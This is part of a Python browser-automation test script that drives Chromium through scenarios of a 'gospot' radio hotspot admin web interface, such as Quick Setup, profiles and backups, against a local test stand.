    status, body = v.command('/execute/async', {'script': "const done = arguments[0]; fetch('/manage/api/profiles').then(async r => done([r.status, await r.text()]))", 'args': []})
    ysf = [p for p in json.loads(body)["profiles"] if p["name"] == "YSF 438.800"]
    equal("new profile", [(p["modes"], p["frequency"]) for p in ysf], [(["FUSION"], "438.800000 MHz")])
    print("PASS Chromium Quick Setup (WIZ-01): on a fresh state (Factory Reset from gospot-defaults.zip, no marker, then the "
          "seeded [Modem] Hardware=, factory callsign NOCALL and password) the admin page opens #setup; station (callsign "
          "checked, factory one refused, RadioID name from DMRIds.dat), modem (grouped, searchable, port from the board's "
          "plan, Check modem says MMDVMHost is not running and starts nothing), frequency (band warning, Duplex shows RX/TX "
          "at once with the 1 Hz warning, back to Simplex), modes DMR+YSF adding their steps, DMR (a BrandMeister master "
          "reveals Hotspot Security, highlighted until set), YSF startup reflector, security (factory password must change, "
          "mismatch refused), summary (the board's masked plan, nothing written) and one Apply: files written, radio "
          "restarted once, mmdvmhost.service enabled, profile 'DMR+YSF 433.450' saved, password written 0600 last and the "
          "HTTPS restart scheduled; no secret in any answer, the page, browser storage, the stored profile or the logs; the "
          "admin page then stays the admin page; the same values typed into Configuration on the same fresh state post the "
          "same form and leave every configuration file, the marker and the password byte-for-byte the same, with the same "
          "restarts; a new profile with Quick Setup from Profiles (frequency, YSF only) is saved without Apply, writing "
          "and restarting nothing", flush=True)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--origin", type=loopback_origin, required=True)
    parser.add_argument("--services", action="store_true")
    parser.add_argument("--expert", action="store_true")
    parser.add_argument("--backup", action="store_true")
    parser.add_argument("--configure", action="store_true")
    parser.add_argument("--css", action="store_true")
    parser.add_argument("--factory", action="store_true")
    parser.add_argument("--wifi", action="store_true")
    parser.add_argument("--calibration", action="store_true")
    parser.add_argument("--jitter", action="store_true")
    parser.add_argument("--tgif", action="store_true")
    parser.add_argument("--hoseline", action="store_true")
    parser.add_argument("--bm", action="store_true")
    parser.add_argument("--dstar", action="store_true")
    parser.add_argument("--monitor", action="store_true")
    parser.add_argument("--modes", action="store_true")
    parser.add_argument("--profiles", action="store_true")
    parser.add_argument("--logs", action="store_true")
    parser.add_argument("--cli", action="store_true")
    parser.add_argument("--setup", action="store_true")
    parser.add_argument("--update", action="store_true")
    parser.add_argument("--key", type=Path, required=True)
    parser.add_argument("--work", type=Path, required=True)
    parser.add_argument("--container", type=stand_name, required=True)
    args = parser.parse_args()
    stand = Stand(args.container)
    original = stand.pair()
    # Only the default settings scenario edits these two lines; --tgif and --bm rewrite the master first.
    changed = None if args.tgif or args.bm else changed_pair(original)
    password = (args.work / "admin-password").read_text().rstrip("\r\n")
    if not password:
        raise ValueError("empty stand admin-password")
    # Snap Chromium's private /tmp cannot see the coordinator's work directory.
    shared = Path.home() / "snap/chromium/common"
    shared.mkdir(parents=True, exist_ok=True)
    # TemporaryDirectory creates a mode-0700 directory for both download and upload.
    with TemporaryDirectory(prefix="write-browser-", dir=shared) as folder:
        with chromium(args.origin, args.key) as command:
            # Basic auth from the credentialed URL below, plus an explicit
            # header for every request: relying on the cached URL credentials
            # alone made the first page of a scenario its 401 error page now
            # and then. Not for Hoseline: with the DevTools header set,
            # audioWorklet.addModule never settles, so Play hangs at
            # "Connecting"; the relay's WebSocket uses the cached credentials.
            token = base64.b64encode(f"gospot:{password}".encode()).decode()
            if not args.hoseline:
                cdp(command, "Network.enable")
                cdp(command, "Network.setExtraHTTPHeaders", headers={"Authorization": "Basic " + token})
            auth = args.origin.replace("://", f"://gospot:{quote(password, safe='')}@", 1)
            command("/url", {"url": auth + "/manage/"})
            wait("the admin page did not open in the browser",
                 lambda: command("/execute/sync", {"script": "return !!document.querySelector('.container')", "args": []}))
            # WIZ-01: the admin page opens Quick Setup while the stand is not set
            # up; the other scenarios chose "Skip, I'll use Configuration".
            command("/execute/sync", {"script": "localStorage.setItem('gospot-setup-skip', '1')" if not args.setup
                                      else "localStorage.removeItem('gospot-setup-skip')", "args": []})
            cdp(command, "Browser.setDownloadBehavior", behavior="allow", downloadPath=folder)
            v = Admin(command, args.origin + "/manage/", 1280, 900, False)
            # /manage/ is the classic admin page; the station settings, DMR
            # services and backup pages live under their own sections.
            if not (args.expert or args.backup or args.configure or args.css or args.factory or args.wifi or args.calibration or args.jitter or args.tgif
                    or args.hoseline or args.bm or args.dstar or args.monitor or args.modes or args.profiles or args.logs or args.cli
                    or args.setup or args.update):
                command("/url", {"url": args.origin + "/manage/#settings"})
                wait("workspace menu did not load", lambda: v.js("return !!document.querySelector('nav a[href=\"#services\"]')"))
            try:
                run_scenario(args, v, stand, folder, original, changed)
            except AssertionError:
                print("DEBUG page:", v.js("return location.href + ' :: ' + document.body.innerHTML.slice(0, 2500)"), flush=True)
                try:
                    print("DEBUG console:", v.command("/se/log", {"type": "browser"}), flush=True)
                except Exception as e:
                    print("DEBUG console unavailable:", e, flush=True)
                raise


def run_scenario(args, v, stand, folder, original, changed):
    if args.expert:
        exercise_expert(v, stand, args.origin, original)
    elif args.backup:
        exercise_backup(v, stand, args.origin, Path(folder), original)
    elif args.configure:
        exercise_configure(v, stand, args.origin, original)
    elif args.css:
        exercise_css(v, stand, args.origin, original)
    elif args.factory:
        exercise_factory(v, stand, args.origin, original)
    elif args.wifi:
        exercise_wifi(v, stand, args.origin, original)
    elif args.calibration:
        exercise_calibration(v, stand, args.origin, original)
    elif args.jitter:
        exercise_jitter(v, stand, args.origin, original)
    elif args.tgif:
        exercise_tgif(v, stand, args.origin, original)
    elif args.hoseline:
        exercise_hoseline(v, stand, args.origin, original)
    elif args.bm:
        exercise_bm(v, stand, args.origin, original)
    elif args.modes:
        exercise_modes(v, stand, args.origin, original)
    elif args.profiles:
        exercise_profiles(v, stand, args.origin, original, Path(folder))
    elif args.monitor:
        exercise_monitor(v, stand, args.origin, original)
    elif args.dstar:
        exercise_dstar(v, stand, args.origin, original)
    elif args.logs:
        exercise_logs(v, stand, args.origin, Path(folder))
    elif args.cli:
        exercise_cli(v, stand, args.origin, original)
    elif args.setup:
        exercise_setup(v, stand, args.origin, original)
    elif args.update:
        exercise_update(v, stand, args.origin, original)
    elif args.services:
        exercise_services(v, stand, original)
    else:
        exercise(v, stand, Path(folder), original, changed)


if __name__ == "__main__":
    try:
        main()
    except (AssertionError, BadZipFile, OSError, RuntimeError, ValueError, subprocess.SubprocessError) as exc:
        sys.exit(f"FAIL: {exc}")
